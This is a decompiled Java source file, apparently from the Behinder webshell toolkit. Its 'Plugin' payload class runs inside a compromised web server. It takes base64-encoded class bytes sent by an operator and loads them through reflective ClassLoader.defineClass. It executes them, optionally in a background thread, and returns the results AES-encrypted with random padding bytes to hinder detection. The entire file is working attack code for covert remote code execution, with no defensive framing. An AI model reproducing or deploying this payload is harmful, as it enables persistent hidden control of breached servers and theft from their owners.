/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.payload.java;

import java.io.ByteArrayOutputStream;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.util.ArrayList;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

public class Plugin
implements Runnable {
    public static String taskID;
    public static String action;
    public static String payload;
    private Object Request;
    private Object Response;
    private Object Session;
    private Object payloadObj;
    private Method payloadMethod;
    private Map<String, Object> taskResult;

    public Plugin() {
    }

    public Plugin(Object payloadObj, Method payloadMethod, Map<String, Object> taskResult) {
        this.payloadObj = payloadObj;
        this.payloadMethod = payloadMethod;
        this.taskResult = taskResult;
    }

    /*
     * WARNING - Removed try catching itself - possible behaviour change.
     * Loose catch block
     */
    public boolean equals(Object obj) {
        block26: {
            HashMap<String, Object> result;
            block25: {
                ClassLoader classLoader;
                Object taskResult;
                result = new HashMap<String, Object>();
                this.fillContext(obj);
                if (action.equals("submit")) {
                    Object pluginBody;
                    if (payload.equals("") && (pluginBody = this.sessionGetAttribute(this.Session, taskID + "_body")) != null) {
                        payload = pluginBody.toString();
                        this.sessionSetAttribute(this.Session, taskID + "_body", null);
                    }
                    if ((taskResult = (HashMap<String, Object>)this.sessionGetAttribute(this.Session, taskID)) != null && taskResult.get("running").toString().equals("true")) {
                        throw new Exception("\u540c\u4e00\u4e2a\u63d2\u4ef6\u53ea\u5141\u8bb8\u540c\u65f6\u8fd0\u884c\u4e00\u4e2a\u4efb\u52a1\u3002");
                    }
                    taskResult = new HashMap<String, Object>();
                    this.sessionSetAttribute(this.Session, taskID, taskResult);
                    classLoader = this.getClass().getClassLoader();
                    Class<ClassLoader> urlClass = ClassLoader.class;
                    Method method = urlClass.getDeclaredMethod("defineClass", byte[].class, Integer.TYPE, Integer.TYPE);
                    method.setAccessible(true);
                    byte[] payloadData = this.base64decode(payload);
                    Class payloadCls = (Class)method.invoke(classLoader, payloadData, 0, payloadData.length);
                    Object payloadObj = payloadCls.newInstance();
                    Method payloadMethod = payloadCls.getDeclaredMethod("execute", Map.class);
                    taskResult.put("running", "true");
                    taskResult.put("result", "");
                    payloadMethod.setAccessible(true);
                    new Thread(new Plugin(payloadObj, payloadMethod, (Map<String, Object>)taskResult)).start();
                    result.put("msg", "\u4efb\u52a1\u63d0\u4ea4\u6210\u529f");
                    result.put("status", "success");
                    break block25;
                }
                if (action.equals("exec")) {
                    taskResult = (Map)this.sessionGetAttribute(this.Session, taskID);
                    if (taskResult != null && taskResult.get("running").toString().equals("true")) {
                        throw new Exception("\u540c\u4e00\u4e2a\u63d2\u4ef6\u53ea\u5141\u8bb8\u540c\u65f6\u8fd0\u884c\u4e00\u4e2a\u4efb\u52a1\u3002");
                    }
                    taskResult = new HashMap();
                    this.sessionSetAttribute(this.Session, taskID, taskResult);
                    classLoader = this.getClass().getClassLoader();
                    Class<ClassLoader> urlClass = ClassLoader.class;
                    Method method = urlClass.getDeclaredMethod("defineClass", byte[].class, Integer.TYPE, Integer.TYPE);
                    method.setAccessible(true);
                    byte[] payloadData = this.base64decode(payload);
                    Class payloadCls = (Class)method.invoke(classLoader, payloadData, 0, payloadData.length);
                    Object payloadObj = payloadCls.newInstance();
                    Method payloadMethod = payloadCls.getDeclaredMethod("execute", Map.class);
                    taskResult.put("running", "true");
                    taskResult.put("result", "");
                    payloadMethod.setAccessible(true);
                    try {
                        payloadMethod.invoke(payloadObj, taskResult);
                        taskResult.put("running", "false");
                        result.put("msg", this.buildTaskResult((Map<String, Object>)taskResult, true));
                        result.put("status", "success");
                    } catch (InvocationTargetException e) {
                        taskResult.put("running", "false");
                        result.put("msg", e.getTargetException().getMessage());
                        result.put("status", "fail");
                    } catch (Exception e) {
                        taskResult.put("running", "false");
                        result.put("msg", e.getMessage());
                        result.put("status", "fail");
                    }
                    break block25;
                }
                if (action.equals("getResult")) {
                    taskResult = (Map)this.sessionGetAttribute(this.Session, taskID);
                    result.put("msg", this.buildTaskResult((Map<String, Object>)taskResult, true));
                    result.put("status", "success");
                    break block25;
                }
                if (action.equals("stop")) {
                    taskResult = (Map)this.sessionGetAttribute(this.Session, taskID);
                    taskResult.put("running", "false");
                    result.put("msg", "success");
                    result.put("status", "success");
                    break block25;
                }
                if (!action.equals("append")) break block25;
                taskResult = this;
                synchronized (taskResult) {
                    Object pluginBody = this.sessionGetAttribute(this.Session, taskID + "_body");
                    if (pluginBody == null) {
                        this.sessionSetAttribute(this.Session, taskID + "_body", payload);
                    } else {
                        this.sessionSetAttribute(this.Session, taskID + "_body", pluginBody + payload);
                    }
                }
                result.put("status", "success");
            }
            try {
                Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write = so.getClass().getMethod("write", byte[].class);
                write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
            } catch (Exception so) {}
            break block26;
            catch (Throwable e) {
                boolean bl;
                try {
                    result.put("msg", e.getMessage());
                    result.put("status", "fail");
                    bl = true;
                } catch (Throwable throwable) {
                    try {
                        Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                        Method write = so.getClass().getMethod("write", byte[].class);
                        write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    } catch (Exception exception) {
                        // empty catch block
                    }
                    throw throwable;
                }
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                } catch (Exception exception) {
                    // empty catch block
                }
                return bl;
            }
        }
        return true;
    }

    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, "AES");
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        bos.write(this.getMagic());
        return bos.toByteArray();
    }

    private String buildJson(Map<String, Object> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version2 = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                Object Encoder2;
                Class<?> Base642;
                if (version2.compareTo("1.9") >= 0) {
                    this.getClass();
                    Base642 = Class.forName("java.util.Base64");
                    Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
                    value = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                } else {
                    this.getClass();
                    Base642 = Class.forName("sun.misc.BASE64Encoder");
                    Encoder2 = Base642.newInstance();
                    value = (String)Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                    value = value.replace("\n", "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    private String buildJsonArray(List<Map<String, Object>> list, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append("[");
        for (Map<String, Object> entity : list) {
            sb.append(this.buildJson(entity, encode) + ",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("]");
        return sb.toString();
    }

    private String buildTaskResult(Map<String, Object> taskResult, boolean encode) throws Exception {
        HashMap<String, Object> result = new HashMap<String, Object>();
        StringBuilder sb = new StringBuilder();
        for (String key : taskResult.keySet()) {
            Object value = taskResult.get(key);
            if (value instanceof String) {
                result.put(key, value.toString());
                continue;
            }
            if (value instanceof HashMap) {
                result.put(key, this.buildJson((Map)value, encode));
                continue;
            }
            if (!(value instanceof ArrayList)) continue;
            result.put(key, this.buildJsonArray((List)value, encode));
        }
        return this.buildJson(result, true);
    }

    private String base64encode(String clearText) throws Exception {
        String result = "";
        String version2 = System.getProperty("java.version");
        if (version2.compareTo("1.9") >= 0) {
            this.getClass();
            Class<?> Base642 = Class.forName("java.util.Base64");
            Object Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
            result = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{clearText.getBytes("UTF-8")});
        } else {
            this.getClass();
            Class<?> Base643 = Class.forName("sun.misc.BASE64Encoder");
            Object Encoder3 = Base643.newInstance();
            result = (String)Encoder3.getClass().getMethod("encode", byte[].class).invoke(Encoder3, new Object[]{clearText.getBytes("UTF-8")});
            result = result.replace("\n", "").replace("\r", "");
        }
        return result;
    }

    private byte[] base64decode(String base64Text) throws Exception {
        byte[] result;
        String version2 = System.getProperty("java.version");
        if (version2.compareTo("1.9") >= 0) {
            this.getClass();
            Class<?> Base642 = Class.forName("java.util.Base64");
            Object Decoder2 = Base642.getMethod("getDecoder", null).invoke(Base642, null);
            result = (byte[])Decoder2.getClass().getMethod("decode", String.class).invoke(Decoder2, base64Text);
        } else {
            this.getClass();
            Class<?> Base643 = Class.forName("sun.misc.BASE64Decoder");
            Object Decoder3 = Base643.newInstance();
            result = (byte[])Decoder3.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder3, base64Text);
        }
        return result;
    }

    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map objMap = (Map)obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private Enumeration sessionGetAttributeNames(Object session) {
        Enumeration result = null;
        try {
            result = (Enumeration)session.getClass().getMethod("getAttributeNames", new Class[0]).invoke(session, new Object[0]);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void sessionRemoveAttribute(Object session, String key) {
        try {
            session.getClass().getMethod("removeAttribute", new Class[0]).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; ++i) {
            buf[i] = (byte)random.nextInt(256);
        }
        return buf;
    }

    @Override
    public void run() {
        try {
            this.payloadMethod.invoke(this.payloadObj, this.taskResult);
        } catch (Exception e) {
            this.taskResult.put("running", "false");
            this.taskResult.put("error", "true");
            this.taskResult.put("result", "\u63d2\u4ef6\u63d0\u4ea4\u5931\u8d25\uff1a" + e.getMessage());
            e.printStackTrace();
        }
    }
}

